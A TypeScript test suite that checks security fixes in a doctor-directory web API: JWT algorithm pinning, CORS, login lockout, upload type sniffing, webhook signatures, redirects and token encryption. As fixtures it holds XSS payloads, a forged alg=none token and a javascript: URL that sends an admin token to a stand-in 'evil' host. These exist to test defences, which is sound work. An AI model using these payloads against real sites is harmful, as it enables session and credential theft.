/**
 * Security hardening: one test (or more) per fix — JWT pinning, production
 * config checks, headers/CORS, body limits, rate limits + lockout, client IP
 * trust, uploads (magic bytes, no SVG), media headers, Stripe webhook signature,
 * open redirects, token encryption at rest, password policy + reset flow,
 * XSS-prone URLs and input bounds.
 */
import assert from "node:assert/strict";
import type { Server } from "node:http";
import { after, before, beforeEach, describe, it } from "node:test";
import jwt from "jsonwebtoken";
import { checkPasswordPolicy, safeHttpUrl, validateProblemReport } from "@doctoresrd/shared";
import { createApp } from "../app";
import { checkSecurityConfig, jwtSecretProblems } from "../config/security";
import { getAllowedCorsOrigins } from "../config/origins";
import { JWT_ISSUER, getJwtSecret, signToken, verifyToken } from "../middleware/auth";
import {
  constantTimeEqual,
  consumePasswordReset,
  createPasswordReset,
  doctorCredentials,
  hashResetToken,
  passwordResetTokens,
  verifyPassword,
} from "../data/authStore";
import { doctors } from "../data/fake";
import { resetAllRateLimitsForTests } from "../services/rateLimit";
import { resetLoginFailEventsForTests } from "../routes/auth";
import { setMediaStore, sniffImageMime, type MediaStore } from "../services/media";
import { allowUnsignedWebhooks, handleStripeWebhook } from "../services/billing";
import { safeReturnUrl } from "../routes/billing";
import {
  decryptSecret,
  encryptSecret,
  encryptSecretStable,
  parseEncryptionKey,
  resetStableCipherForTests,
} from "../services/tokenCrypto";
import { TABLES, applySnapshot, buildCollectContext, takeRowsNeedingRewrite, type DbSnapshot, type Row } from "../data/persistence/tables";
import { getCalendarConnection, setCalendarConnection, clearCalendarConnection } from "../data/calendarStore";

const TINY_PNG =
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==";
const SVG_XSS = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>').toString("base64");
const HTML_XSS = Buffer.from("<html><script>alert(document.cookie)</script></html>").toString("base64");

let server: Server;
let base = "";

before(async () => {
  process.env.FRONTEND_URL = "https://www.doctoresrd.com";
  process.env.CORS_ORIGINS = "https://doctoresrd.com";
  const app = createApp();
  server = await new Promise((resolve) => {
    const s = app.listen(0, "127.0.0.1", () => resolve(s));
  });
  const addr = server.address();
  if (!addr || typeof addr === "string") throw new Error("no address");
  base = `http://127.0.0.1:${addr.port}`;
});

after(async () => {
  await new Promise<void>((resolve) => server.close(() => resolve()));
});

beforeEach(() => {
  resetAllRateLimitsForTests();
  resetLoginFailEventsForTests();
});

async function call(path: string, init: RequestInit & { ip?: string } = {}) {
  const { ip, ...rest } = init;
  const res = await fetch(`${base}${path}`, {
    ...rest,
    headers: {
      ...(rest.body ? { "Content-Type": "application/json" } : {}),
      ...(ip ? { "X-Forwarded-For": ip } : {}),
      ...((rest.headers as Record<string, string>) ?? {}),
    },
  });
  const text = await res.text();
  let json: any = null;
  try {
    json = text ? JSON.parse(text) : null;
  } catch {
    /* not json */
  }
  return { status: res.status, headers: res.headers, json, text };
}

function withEnv<T>(vars: Record<string, string | undefined>, fn: () => T): T {
  const prev: Record<string, string | undefined> = {};
  for (const [k, v] of Object.entries(vars)) {
    prev[k] = process.env[k];
    if (v === undefined) delete process.env[k];
    else process.env[k] = v;
  }
  try {
    return fn();
  } finally {
    for (const [k, v] of Object.entries(prev)) {
      if (v === undefined) delete process.env[k];
      else process.env[k] = v;
    }
  }
}

const doctorToken = (id = "doc-1") => signToken({ sub: id, role: "doctor", email: `${id}@example.com` });
const patientAuth = () => ({ Authorization: `Bearer ${signToken({ sub: "pat-1", role: "patient", email: "paciente@example.com" })}` });

/* ------------------------------------------------------------------ */

describe("JWT: algorithm pinning, issuer, payload, expiry", () => {
  it("rejects alg=none, foreign issuer, wrong secret, bad roles and OAuth-state tokens", () => {
    const secret = getJwtSecret();
    const none = jwt.sign({ sub: "admin-1", role: "admin", iss: JWT_ISSUER }, "", { algorithm: "none" as jwt.Algorithm });
    assert.throws(() => verifyToken(none));
    const hs512 = jwt.sign({ sub: "admin-1", role: "admin" }, secret, { algorithm: "HS512", issuer: JWT_ISSUER });
    assert.throws(() => verifyToken(hs512), "only HS256");
    const noIss = jwt.sign({ sub: "admin-1", role: "admin" }, secret, { algorithm: "HS256" });
    assert.throws(() => verifyToken(noIss), "issuer required");
    const wrongSecret = jwt.sign({ sub: "admin-1", role: "admin" }, "another-secret-another-secret-123", { algorithm: "HS256", issuer: JWT_ISSUER });
    assert.throws(() => verifyToken(wrongSecret));
    const superuser = jwt.sign({ sub: "x", role: "superuser" }, secret, { algorithm: "HS256", issuer: JWT_ISSUER });
    assert.throws(() => verifyToken(superuser), "unknown role");
    const state = jwt.sign({ sub: "doc-1", role: "doctor", purpose: "gcal_oauth" }, secret, { algorithm: "HS256", issuer: JWT_ISSUER });
    assert.throws(() => verifyToken(state), "purpose tokens are not sessions");
    assert.equal(verifyToken(doctorToken()).sub, "doc-1");
  });

  it("tokens expire: admin 8h, doctor 3d by default", () => {
    const admin = jwt.decode(signToken({ sub: "admin-1", role: "admin", email: "admin" })) as { iat: number; exp: number };
    assert.equal(admin.exp - admin.iat, 8 * 3600);
    const doc = jwt.decode(doctorToken()) as { iat: number; exp: number };
    assert.equal(doc.exp - doc.iat, 3 * 24 * 3600);
  });

  it("production refuses a missing, default or short JWT_SECRET", () => {
    for (const bad of [undefined, "dev-only-change-me-doctoresrd", "short-secret"]) {
      withEnv({ NODE_ENV: "production", JWT_SECRET: bad }, () => {
        assert.throws(() => getJwtSecret(), /Insecure JWT configuration/);
      });
    }
    withEnv({ NODE_ENV: "production", JWT_SECRET: "0123456789abcdef".repeat(4) }, () => {
      assert.equal(getJwtSecret().length, 64);
    });
    assert.deepEqual(jwtSecretProblems("aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa").length, 1, "low variety");
  });

  it("startup config check: production errors vs dev warnings", () => {
    const prod = checkSecurityConfig({ NODE_ENV: "production", USE_FAKE_DATA: "false", JWT_SECRET: "weak" });
    assert.ok(prod.errors.some((e) => e.includes("JWT_SECRET")));
    assert.ok(prod.errors.some((e) => e.includes("TOKEN_ENCRYPTION_KEY")));
    const ok = checkSecurityConfig({
      NODE_ENV: "production",
      USE_FAKE_DATA: "false",
      JWT_SECRET: "9f8e7d6c5b4a39281706f5e4d3c2b1a0".repeat(2),
      TOKEN_ENCRYPTION_KEY: "ab".repeat(32),
      REVIEW_IP_SALT: "salt",
    });
    assert.deepEqual(ok.errors, []);
    const dev = checkSecurityConfig({ NODE_ENV: "development" });
    assert.deepEqual(dev.errors, []);
    assert.ok(dev.warnings.length > 0);
  });
});

describe("security headers and CORS", () => {
  it("API responses carry helmet headers (CSP, HSTS, nosniff, frame deny, referrer)", async () => {
    const r = await call("/health");
    assert.match(r.headers.get("content-security-policy") ?? "", /default-src 'none'.*frame-ancestors 'none'/);
    assert.match(r.headers.get("strict-transport-security") ?? "", /max-age=31536000; includeSubDomains/);
    assert.equal(r.headers.get("x-content-type-options"), "nosniff");
    assert.equal(r.headers.get("x-frame-options"), "DENY");
    assert.equal(r.headers.get("referrer-policy"), "no-referrer");
    assert.equal(r.headers.get("x-powered-by"), null);
  });

  it("CORS: allowed origin gets ACAO, unknown origin does not", async () => {
    const ok = await call("/auth/doctor/login", {
      method: "OPTIONS",
      headers: { Origin: "https://www.doctoresrd.com", "Access-Control-Request-Method": "POST", "Access-Control-Request-Headers": "content-type,authorization" },
    });
    assert.equal(ok.headers.get("access-control-allow-origin"), "https://www.doctoresrd.com");
    assert.match(ok.headers.get("access-control-allow-headers") ?? "", /Authorization/i);
    assert.equal(ok.headers.get("access-control-allow-credentials"), "true"); // httpOnly cookie sessions
    assert.match(ok.headers.get("access-control-allow-headers") ?? "", /X-DRD-CSRF/i);
    // Password re-prompt flows (sign, approve, sensitive grants) send X-DRD-Reauth from the browser.
    const reauth = await call("/auxiliares/firmas/sign", {
      method: "OPTIONS",
      headers: { Origin: "https://www.doctoresrd.com", "Access-Control-Request-Method": "POST", "Access-Control-Request-Headers": "content-type,x-drd-csrf,x-drd-reauth" },
    });
    assert.equal(reauth.headers.get("access-control-allow-origin"), "https://www.doctoresrd.com");
    assert.match(reauth.headers.get("access-control-allow-headers") ?? "", /X-DRD-Reauth/i);
    const evil = await call("/auth/doctor/login", {
      method: "OPTIONS",
      headers: { Origin: "https://evil.example", "Access-Control-Request-Method": "POST" },
    });
    assert.equal(evil.headers.get("access-control-allow-origin"), null);
  });

  it("production drops localhost / http origins from the CORS list", () => {
    const list = getAllowedCorsOrigins({
      NODE_ENV: "production",
      FRONTEND_URL: "https://www.doctoresrd.com",
      CORS_ORIGINS: "https://doctoresrd.com,http://localhost:5173,http://insecure.example,https://web-lemon-three-49.vercel.app/",
    });
    assert.deepEqual(list, ["https://www.doctoresrd.com", "https://doctoresrd.com", "https://web-lemon-three-49.vercel.app"]);
    const dev = getAllowedCorsOrigins({ NODE_ENV: "development", FRONTEND_URL: "http://localhost:5173" });
    assert.deepEqual(dev, ["http://localhost:5173"]);
  });

  it("JSON bodies over 200 KB are refused (413) outside the upload routes", async () => {
    const r = await call("/auth/doctor/login", {
      method: "POST",
      body: JSON.stringify({ email: "a@b.co", password: "x".repeat(300 * 1024) }),
    });
    assert.equal(r.status, 413);
  });
});

describe("rate limits, lockout and client IP trust", () => {
  const badLogin = (email: string, ip: string) =>
    call("/auth/doctor/login", { method: "POST", ip, body: JSON.stringify({ email, password: "Wrong-Password-1" }) });

  it("locks an account after 10 failed logins, even from rotating IPs", async () => {
    for (let i = 0; i < 10; i++) assert.equal((await badLogin("maria.fernandez@example.com", `198.51.100.${i + 1}`)).status, 401);
    const locked = await badLogin("maria.fernandez@example.com", "198.51.100.200");
    assert.equal(locked.status, 429);
    assert.ok(Number(locked.headers.get("retry-after")) > 0);
    // Correct password is refused while locked, too.
    const good = await call("/auth/doctor/login", {
      method: "POST",
      ip: "198.51.100.201",
      body: JSON.stringify({ email: "maria.fernandez@example.com", password: "password123" }),
    });
    assert.equal(good.status, 429);
  });

  it("caps failed logins per IP (20 / 15 min) across accounts", async () => {
    for (let i = 0; i < 20; i++) assert.equal((await badLogin(`nobody${i}@example.com`, "203.0.113.9")).status, 401);
    assert.equal((await badLogin("other@example.com", "203.0.113.9")).status, 429);
    assert.equal((await badLogin("other@example.com", "203.0.113.10")).status, 401, "another IP is unaffected");
  });

  it("admin login is locked out after repeated failures", async () => {
    for (let i = 0; i < 10; i++) {
      const r = await call("/auth/admin/login", { method: "POST", ip: `192.0.2.${i + 1}`, body: JSON.stringify({ username: "admin", password: "nope" }) });
      assert.equal(r.status, 401);
    }
    const r = await call("/auth/admin/login", { method: "POST", ip: "192.0.2.99", body: JSON.stringify({ username: "admin", password: "nope" }) });
    assert.equal(r.status, 429);
  });

  it("a spoofed left-most X-Forwarded-For entry does not dodge the per-IP limit", async () => {
    // Behind one trusted proxy the API uses the right-most entry (added by the proxy).
    for (let i = 0; i < 20; i++) {
      assert.equal((await badLogin(`spoof${i}@example.com`, `10.0.0.${i + 1}, 203.0.113.50`)).status, 401);
    }
    assert.equal((await badLogin("spoof-last@example.com", "10.9.9.9, 203.0.113.50")).status, 429);
  });

  it("sign-ups are capped per IP and follow the password policy", async () => {
    const weak = await call("/auth/doctor/register", { method: "POST", ip: "198.51.100.77", body: JSON.stringify({ acceptTerms: true, email: "w@example.com", password: "password123", name: "Dr. W" }) });
    assert.equal(weak.status, 400);
    assert.equal(weak.json.code, "WEAK_PASSWORD");
    for (let i = 0; i < 4; i++) {
      const r = await call("/auth/doctor/register", {
        method: "POST",
        ip: "198.51.100.77",
        body: JSON.stringify({ acceptTerms: true, email: `cap${i}-${Date.now()}@example.com`, password: "Una-Clave-Larga-1", name: `Dr. Cap ${i}` }),
      });
      assert.equal(r.status, 201);
    }
    const capped = await call("/auth/doctor/register", { method: "POST", ip: "198.51.100.77", body: JSON.stringify({ acceptTerms: true, email: "cap-x@example.com", password: "Una-Clave-Larga-1", name: "Dr. X" }) });
    assert.equal(capped.status, 429);
  });

  it("reviews and bookings are rate-limited per IP", async () => {
    for (let i = 0; i < 5; i++) {
      const r = await call("/reviews", { method: "POST", ip: "203.0.113.120", headers: patientAuth(), body: JSON.stringify({ doctorId: "doc-1", comment: `Muy buena atención ${i}`, patientDisplayName: "Paciente" }) });
      assert.equal(r.status, 201);
    }
    const limited = await call("/reviews", { method: "POST", ip: "203.0.113.120", headers: patientAuth(), body: JSON.stringify({ doctorId: "doc-1", comment: "Otra", patientDisplayName: "Paciente" }) });
    assert.equal(limited.status, 429);

    for (let i = 0; i < 10; i++) {
      const r = await call("/bookings", { method: "POST", ip: "203.0.113.121", body: JSON.stringify({ doctorId: "doc-1", slotId: "no-such-slot" }) });
      assert.notEqual(r.status, 429);
    }
    const b = await call("/bookings", { method: "POST", ip: "203.0.113.121", body: JSON.stringify({ doctorId: "doc-1", slotId: "no-such-slot" }) });
    assert.equal(b.status, 429);
  });

  it("review and booking fields are bounded", async () => {
    const longReview = await call("/reviews", { method: "POST", ip: "203.0.113.130", headers: patientAuth(), body: JSON.stringify({ doctorId: "doc-1", comment: "x".repeat(2001), patientDisplayName: "P" }) });
    assert.equal(longReview.status, 400);
    const badPhone = await call("/bookings", { method: "POST", ip: "203.0.113.131", body: JSON.stringify({ doctorId: "doc-1", slotId: "s", patientName: "P", cedula: "00112345678", phone: "<script>", email: "a@b.co" }) });
    assert.equal(badPhone.status, 400);
    const badEmail = await call("/bookings", { method: "POST", ip: "203.0.113.131", body: JSON.stringify({ doctorId: "doc-1", slotId: "s", patientName: "P", cedula: "00112345678", phone: "8095550100", email: "not-an-email" }) });
    assert.equal(badEmail.json.code, "INVALID_EMAIL");
  });
});

describe("uploads and /media", () => {
  it("sniffs JPEG/PNG/WebP by magic bytes and rejects SVG/HTML", () => {
    assert.equal(sniffImageMime(Buffer.from(TINY_PNG, "base64")), "image/png");
    assert.equal(sniffImageMime(Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0, 0])), "image/jpeg");
    assert.equal(sniffImageMime(Buffer.concat([Buffer.from("RIFF"), Buffer.alloc(4), Buffer.from("WEBPVP8 ")])), "image/webp");
    assert.equal(sniffImageMime(Buffer.from(SVG_XSS, "base64")), null);
    assert.equal(sniffImageMime(Buffer.from(HTML_XSS, "base64")), null);
  });

  it("POST /doctors/me/photo refuses SVG/HTML even when labelled image/png; stores the sniffed type", async () => {
    const saved: Array<{ mimeType: string }> = [];
    const store: MediaStore = {
      storage: "database",
      async save(input) {
        saved.push({ mimeType: input.mimeType });
        return { id: "img_test.png", url: `${input.baseUrl}/media/img_test.png` };
      },
      async get() {
        return null;
      },
    };
    setMediaStore(store);
    try {
      const auth = { Authorization: `Bearer ${doctorToken()}` };
      for (const data of [SVG_XSS, HTML_XSS]) {
        const r = await call("/doctors/me/photo", { method: "POST", headers: auth, body: JSON.stringify({ mimeType: "image/png", dataBase64: data }) });
        assert.equal(r.status, 400);
        assert.equal(r.json.code, "UNSUPPORTED_IMAGE_TYPE");
      }
      const ok = await call("/doctors/me/photo", { method: "POST", headers: auth, body: JSON.stringify({ mimeType: "image/svg+xml", dataBase64: TINY_PNG }) });
      assert.equal(ok.status, 200);
      assert.deepEqual(saved, [{ mimeType: "image/png" }]);
    } finally {
      setMediaStore(null);
    }
  });

  it("GET /media/:id: nosniff, inline disposition, sandbox CSP; non-image types are never served", async () => {
    setMediaStore({
      storage: "database",
      async save() {
        throw new Error("unused");
      },
      async get(id: string) {
        if (id === "img_ok.png") return { mimeType: "image/png", data: Buffer.from(TINY_PNG, "base64") };
        if (id === "img_bad.svg") return { mimeType: "image/svg+xml", data: Buffer.from(SVG_XSS, "base64") };
        return null;
      },
    });
    try {
      const ok = await fetch(`${base}/media/img_ok.png`);
      assert.equal(ok.status, 200);
      assert.equal(ok.headers.get("content-type"), "image/png");
      assert.equal(ok.headers.get("x-content-type-options"), "nosniff");
      assert.equal(ok.headers.get("content-disposition"), "inline");
      assert.match(ok.headers.get("content-security-policy") ?? "", /sandbox/);
      assert.equal(ok.headers.get("cross-origin-resource-policy"), "cross-origin");
      const bad = await fetch(`${base}/media/img_bad.svg`);
      assert.equal(bad.status, 404);
    } finally {
      setMediaStore(null);
    }
  });
});

describe("profile input validation (XSS-prone URLs, bounds)", () => {
  const auth = () => ({ Authorization: `Bearer ${doctorToken("doc-3")}` });

  it("rejects javascript:/data: photo and cover URLs; keeps https", async () => {
    for (const bad of ["javascript:alert(1)", "data:text/html;base64,PHNjcmlwdD4=", "//evil.example/x.png"]) {
      const r = await call("/doctors/me/profile", { method: "POST", headers: auth(), body: JSON.stringify({ photoUrl: bad }) });
      assert.equal(r.status, 400, bad);
      assert.equal(r.json.code, "INVALID_IMAGE_URL");
    }
    const ok = await call("/doctors/me/profile", { method: "POST", headers: auth(), body: JSON.stringify({ coverUrl: "https://api.doctoresrd.com/media/img_x.png" }) });
    assert.equal(ok.status, 200);
  });

  it("rejects oversized bio, malformed hours and too many consultorios", async () => {
    const bio = await call("/doctors/me/profile", { method: "POST", headers: auth(), body: JSON.stringify({ bio: "x".repeat(4001) }) });
    assert.equal(bio.json.code, "BIO_TOO_LONG");
    const hours = await call("/doctors/me/hours", { method: "PUT", headers: auth(), body: JSON.stringify({ hours: [{ dayOfWeek: 9, openTime: "<b>", closeTime: "25:00" }] }) });
    assert.equal(hours.json.code, "INVALID_HOURS");
    const locs = Array.from({ length: 21 }, (_, i) => ({ name: `C${i}`, address: "Calle 1" }));
    const many = await call("/doctors/me/profile", { method: "POST", headers: auth(), body: JSON.stringify({ locations: locs }) });
    assert.equal(many.json.code, "INVALID_LOCATIONS");
  });

  it("slot generation range is bounded", async () => {
    const r = await call("/doctors/me/slots/generate", {
      method: "POST",
      headers: auth(),
      body: JSON.stringify({ from: "2026-01-01T00:00:00Z", to: "2030-01-01T00:00:00Z" }),
    });
    assert.equal(r.status, 400);
    assert.equal(r.json.code, "RANGE_TOO_LARGE");
  });

  it("problem reports drop javascript: page URLs (admin panel renders them as links)", () => {
    const base = { type: "other", description: "Algo no funciona en la página" };
    const bad = validateProblemReport({ ...base, pageUrl: "javascript:fetch('//evil/'+localStorage.doctoresrd_admin_token)" });
    assert.ok(bad.ok && bad.value.pageUrl === undefined);
    const good = validateProblemReport({ ...base, pageUrl: "https://www.doctoresrd.com/doctor" });
    assert.ok(good.ok && good.value.pageUrl === "https://www.doctoresrd.com/doctor");
    assert.equal(safeHttpUrl("javascript:alert(1)"), null);
    assert.equal(safeHttpUrl(" https://x.example/a "), "https://x.example/a");
  });
});

describe("Stripe webhook and checkout redirects", () => {
  it("unsigned webhooks are refused in production, allowed only in dev/test", async () => {
    assert.equal(allowUnsignedWebhooks({ NODE_ENV: "production" }), false);
    assert.equal(allowUnsignedWebhooks({ NODE_ENV: "test" }), true);
    assert.equal(allowUnsignedWebhooks({ NODE_ENV: "production", ALLOW_UNSIGNED_WEBHOOKS: "true" }), true);
    const prev = { n: process.env.NODE_ENV, s: process.env.STRIPE_WEBHOOK_SECRET, j: process.env.JWT_SECRET };
    process.env.NODE_ENV = "production";
    delete process.env.STRIPE_WEBHOOK_SECRET;
    try {
      const forged = JSON.stringify({
        id: "evt_forged",
        type: "customer.subscription.deleted",
        data: { object: { metadata: { doctorId: "doc-1" } } },
      });
      await assert.rejects(handleStripeWebhook(Buffer.from(forged), undefined), (e: { code?: string }) => e.code === "WEBHOOK_SIGNATURE_INVALID");
    } finally {
      if (prev.n === undefined) delete process.env.NODE_ENV;
      else process.env.NODE_ENV = prev.n;
      if (prev.s !== undefined) process.env.STRIPE_WEBHOOK_SECRET = prev.s;
    }
  });

  it("checkout success/cancel URLs must point at our own web origins", () => {
    const fallback = "https://www.doctoresrd.com/doctor?billing=success";
    assert.equal(safeReturnUrl("https://evil.example/phish", fallback), fallback);
    assert.equal(safeReturnUrl("javascript:alert(1)", fallback), fallback);
    assert.equal(safeReturnUrl("https://user:pw@www.doctoresrd.com/x", fallback), fallback);
    assert.equal(safeReturnUrl("https://www.doctoresrd.com/doctor?billing=ok", fallback), "https://www.doctoresrd.com/doctor?billing=ok");
    assert.equal(safeReturnUrl(undefined, fallback), fallback);
  });
});

describe("Google refresh tokens encrypted at rest (AES-256-GCM)", () => {
  const KEY = "1f".repeat(32);

  it("round-trips, detects tampering, passes legacy plaintext through", () => {
    const key = parseEncryptionKey(KEY)!;
    const enc = encryptSecret("1//refresh-token-value", key);
    assert.match(enc, /^enc:v1:/);
    assert.ok(!enc.includes("refresh-token-value"));
    assert.equal(decryptSecret(enc, key), "1//refresh-token-value");
    assert.notEqual(encryptSecret("1//refresh-token-value", key), enc, "random IV");
    const parts = enc.split(":");
    parts[4] = Buffer.from("tampered").toString("base64url");
    assert.throws(() => decryptSecret(parts.join(":"), key));
    assert.throws(() => decryptSecret(enc, parseEncryptionKey("2e".repeat(32))));
    assert.equal(decryptSecret("legacy-plaintext", key), "legacy-plaintext");
    assert.equal(parseEncryptionKey("too-short"), null);
  });

  it("persistence stores ciphertext, reloads plaintext, keeps ciphertext stable, re-writes legacy rows", () => {
    withEnv({ TOKEN_ENCRYPTION_KEY: KEY }, () => {
      resetStableCipherForTests();
      setCalendarConnection({ doctorId: "doc-1", refreshToken: "1//secret-rt", email: "m@gmail.com", connectedAt: "2026-09-03T00:00:00.000Z" });
      try {
        const collect = () => {
          const ctx = buildCollectContext(() => undefined);
          const out: Record<string, Row[]> = {};
          for (const t of TABLES) out[t.name] = t.collect(ctx);
          return out;
        };
        const rows = collect();
        const docRow = rows.doctor!.find((r) => r.id === "doc-1")!;
        const stored = String(docRow.googleCalendarRefreshToken);
        assert.match(stored, /^enc:v1:/);
        assert.ok(!JSON.stringify(rows).includes("1//secret-rt"), "plaintext never reaches a DB row");
        assert.equal(String(collect().doctor!.find((r) => r.id === "doc-1")!.googleCalendarRefreshToken), stored, "stable across flushes");

        const snapshot = (mutate?: (r: Row) => void): DbSnapshot => {
          const snap = {} as DbSnapshot;
          for (const t of TABLES) {
            snap[t.name] = rows[t.name]!.map((r) => {
              const o: Row = JSON.parse(JSON.stringify(r));
              for (const f of [...(t.dateFields ?? []), ...(t.dateOnlyFields ?? [])]) {
                if (o[f] !== null && o[f] !== undefined) {
                  o[f] = new Date(t.dateOnlyFields?.includes(f) ? `${o[f]}T00:00:00.000Z` : String(o[f]));
                }
              }
              if (t.name === "doctor" && o.id === "doc-1" && mutate) mutate(o);
              return o;
            });
          }
          return snap;
        };
        resetStableCipherForTests();
        applySnapshot(snapshot());
        assert.equal(getCalendarConnection("doc-1")?.refreshToken, "1//secret-rt");
        assert.deepEqual(takeRowsNeedingRewrite(), []);
        assert.equal(encryptSecretStable("1//secret-rt"), stored, "seeded from the DB value");

        // Legacy plaintext row (before this change): still read, flagged for re-write.
        resetStableCipherForTests();
        applySnapshot(snapshot((o) => (o.googleCalendarRefreshToken = "1//legacy-plain")));
        assert.equal(getCalendarConnection("doc-1")?.refreshToken, "1//legacy-plain");
        assert.deepEqual(takeRowsNeedingRewrite(), ["doctor:doc-1"]);
      } finally {
        clearCalendarConnection("doc-1");
        resetStableCipherForTests();
      }
    });
  });
});

describe("passwords: policy, constant-time admin check, reset flow", () => {
  it("policy: ≥10 chars, ≤72 bytes, not common, not the email", () => {
    assert.equal(checkPasswordPolicy("short").ok, false);
    assert.equal(checkPasswordPolicy("password123").ok, false);
    assert.equal(checkPasswordPolicy("aaaaaaaaaaaa").ok, false);
    assert.equal(checkPasswordPolicy("x".repeat(73)).ok, false);
    assert.equal(checkPasswordPolicy("maria.fernandez", "maria.fernandez@example.com").ok, false);
    assert.equal(checkPasswordPolicy("Una-Clave-Larga-1").ok, true);
  });

  it("constantTimeEqual", () => {
    assert.equal(constantTimeEqual("abc", "abc"), true);
    assert.equal(constantTimeEqual("abc", "abd"), false);
    assert.equal(constantTimeEqual("abc", "abcd"), false);
  });

  it("reset tokens are stored hashed, single-use, expire, and set a new password", async () => {
    const doc = doctors.find((d) => d.id === "doc-5")!;
    const cred = doctorCredentials.find((c) => c.doctorId === doc.id)!;
    const prevHash = cred.passwordHash;
    try {
      const { token, resetUrl } = createPasswordReset(doc.id);
      assert.ok(resetUrl.endsWith(token));
      assert.ok(!passwordResetTokens.some((t) => t.token === token), "raw token not stored");
      assert.ok(passwordResetTokens.some((t) => t.token === hashResetToken(token)));

      const weak = await call("/auth/doctor/password-reset", { method: "POST", ip: "198.51.100.5", body: JSON.stringify({ token, password: "password123" }) });
      assert.equal(weak.json.code, "WEAK_PASSWORD");
      const ok = await call("/auth/doctor/password-reset", { method: "POST", ip: "198.51.100.5", body: JSON.stringify({ token, password: "Nueva-Clave-Segura-9" }) });
      assert.equal(ok.status, 200);
      assert.equal(await verifyPassword("Nueva-Clave-Segura-9", cred.passwordHash), true);
      const reuse = await call("/auth/doctor/password-reset", { method: "POST", ip: "198.51.100.5", body: JSON.stringify({ token, password: "Otra-Clave-Segura-9" }) });
      assert.equal(reuse.json.code, "INVALID_RESET_TOKEN");

      const second = createPasswordReset(doc.id);
      passwordResetTokens.find((t) => t.doctorId === doc.id)!.expiresAt = Date.now() - 1;
      await assert.rejects(consumePasswordReset(second.token, "Otra-Clave-Segura-9"), (e: { code?: string }) => e.code === "INVALID_RESET_TOKEN");
    } finally {
      cred.passwordHash = prevHash;
    }
  });
});
